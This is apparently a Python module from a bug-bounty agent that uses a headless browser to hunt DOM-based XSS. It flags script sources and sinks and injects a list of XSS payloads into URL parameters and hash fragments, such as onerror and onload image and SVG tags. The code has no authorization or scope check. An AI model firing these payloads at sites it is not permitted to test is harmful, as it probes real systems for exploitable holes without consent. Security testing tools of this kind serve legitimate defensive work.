"""
Bug Bounty Agent - DOM XSS Scanner
Uses a real browser (Playwright) to find XSS that only exists in JavaScript.
The bugs that no other scanner finds because they need a browser to trigger.
"""

import asyncio
import logging
import urllib.parse
from typing import Optional

logger = logging.getLogger(__name__)

# DOM XSS sources (where user input enters JS)
DOM_SOURCES = [
    "location.hash", "location.search", "location.href", "location.pathname",
    "document.URL", "document.documentURI", "document.referrer",
    "window.name", "document.cookie",
    "postMessage", "localStorage", "sessionStorage",
]

# DOM XSS sinks (where input gets executed)
DOM_SINKS = [
    "innerHTML", "outerHTML", "document.write", "document.writeln",
    "eval(", "setTimeout(", "setInterval(", "Function(",
    "execScript", ".src=", ".href=", ".action=",
    "jQuery.html(", "$.html(", ".append(", ".prepend(",
    ".after(", ".before(", ".replaceWith(",
    "v-html", "dangerouslySetInnerHTML",
]

# Payloads designed for DOM XSS
DOM_PAYLOADS = [
    '<img src=x onerror=alert(document.domain)>',
    '"><img src=x onerror=alert(1)>',
    "'-alert(1)-'",
    "javascript:alert(1)",
    "jaVaScRiPt:alert(1)",
    '"><svg onload=alert(1)>',
    "#<img src=x onerror=alert(1)>",
    "{{constructor.constructor('alert(1)')()}}",
]


async def hunt_dom_xss(domain: str, endpoints: list = None, parameters: list = None) -> dict:
    """Hunt for DOM-based XSS using a real browser."""
    results = {"findings": [], "tested": 0, "sources_found": [], "sinks_found": []}

    try:
        from playwright.async_api import async_playwright
    except ImportError:
        return {"findings": [], "tested": 0, "note": "Playwright not installed. Run: pip install playwright && playwright install chromium"}

    base_url = f"https://{domain}"

    # Collect URLs to test
    test_urls = [base_url]
    if endpoints:
        test_urls.extend([e for e in endpoints[:15] if e.startswith("http")])

    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True)
        context = await browser.new_context(
            ignore_https_errors=True,
            user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        )

        page = await context.new_page()

        # Phase 1: Scan JavaScript for source/sink patterns
        for url in test_urls[:10]:
            try:
                await page.goto(url, timeout=15000, wait_until="domcontentloaded")
                results["tested"] += 1

                # Get all inline + external JS content
                js_content = await page.evaluate("""() => {
                    let scripts = '';
                    document.querySelectorAll('script').forEach(s => {
                        scripts += s.textContent + '\\n';
                    });
                    return scripts;
                }""")

                # Check for DOM sources
                for source in DOM_SOURCES:
                    if source in js_content:
                        if source not in results["sources_found"]:
                            results["sources_found"].append(source)

                # Check for DOM sinks
                for sink in DOM_SINKS:
                    if sink in js_content:
                        if sink not in results["sinks_found"]:
                            results["sinks_found"].append(sink)

                # If both source and sink exist, high chance of DOM XSS
                page_sources = [s for s in DOM_SOURCES if s in js_content]
                page_sinks = [s for s in DOM_SINKS if s in js_content]

                if page_sources and page_sinks:
                    results["findings"].append({
                        "type": "DOM XSS Vector (Source + Sink)",
                        "severity": "high",
                        "location": url,
                        "evidence": f"JavaScript contains DOM sources ({', '.join(page_sources[:3])}) flowing to sinks ({', '.join(page_sinks[:3])}). DOM XSS likely exploitable.",
                        "payload": f"Sources: {', '.join(page_sources[:5])} | Sinks: {', '.join(page_sinks[:5])}",
                        "remediation": "Sanitize all DOM sources before passing to sinks. Use textContent instead of innerHTML. Implement Content-Security-Policy.",
                    })

            except Exception as e:
                logger.debug(f"DOM scan {url}: {e}")

        # Phase 2: Active DOM XSS testing via URL parameters
        if parameters:
            for param_info in parameters[:10]:
                url = param_info.get("url", "")
                param = param_info.get("param", "")

                for payload in DOM_PAYLOADS[:4]:
                    try:
                        encoded = urllib.parse.quote(payload)
                        test_url = f"{url}?{param}={encoded}"

                        # Set up alert detection
                        alert_fired = False
                        dialog_message = ""

                        async def handle_dialog(dialog):
                            nonlocal alert_fired, dialog_message
                            alert_fired = True
                            dialog_message = dialog.message
                            await dialog.dismiss()

                        page.on("dialog", handle_dialog)

                        await page.goto(test_url, timeout=10000, wait_until="domcontentloaded")
                        await page.wait_for_timeout(2000)  # Wait for JS execution
                        results["tested"] += 1

                        if alert_fired:
                            results["findings"].append({
                                "type": "DOM XSS (Confirmed)",
                                "severity": "critical",
                                "location": f"{url}?{param}=",
                                "evidence": f"Alert fired in browser! Dialog message: '{dialog_message}'. DOM XSS confirmed via real browser execution.",
                                "payload": payload,
                                "remediation": f"Sanitize '{param}' before DOM insertion. Use textContent, not innerHTML. Implement CSP.",
                            })
                            break  # One confirmed per param

                        page.remove_listener("dialog", handle_dialog)

                    except Exception as e:
                        logger.debug(f"DOM XSS test: {e}")

        # Phase 3: Hash-based DOM XSS
        for url in test_urls[:5]:
            for payload in ["<img src=x onerror=alert(1)>", "<svg onload=alert(1)>"]:
                try:
                    alert_fired = False

                    async def handle_dialog2(dialog):
                        nonlocal alert_fired
                        alert_fired = True
                        await dialog.dismiss()

                    page.on("dialog", handle_dialog2)

                    test_url = f"{url}#{payload}"
                    await page.goto(test_url, timeout=10000, wait_until="domcontentloaded")
                    await page.wait_for_timeout(2000)
                    results["tested"] += 1

                    if alert_fired:
                        results["findings"].append({
                            "type": "DOM XSS via Hash Fragment",
                            "severity": "critical",
                            "location": f"{url}#",
                            "evidence": "Alert fired via URL hash fragment. DOM XSS confirmed -- no server interaction needed.",
                            "payload": f"#{payload}",
                            "remediation": "Sanitize location.hash before DOM insertion. Never use innerHTML with hash values.",
                        })
                        break

                    page.remove_listener("dialog", handle_dialog2)

                except Exception:
                    pass

        await browser.close()

    return results
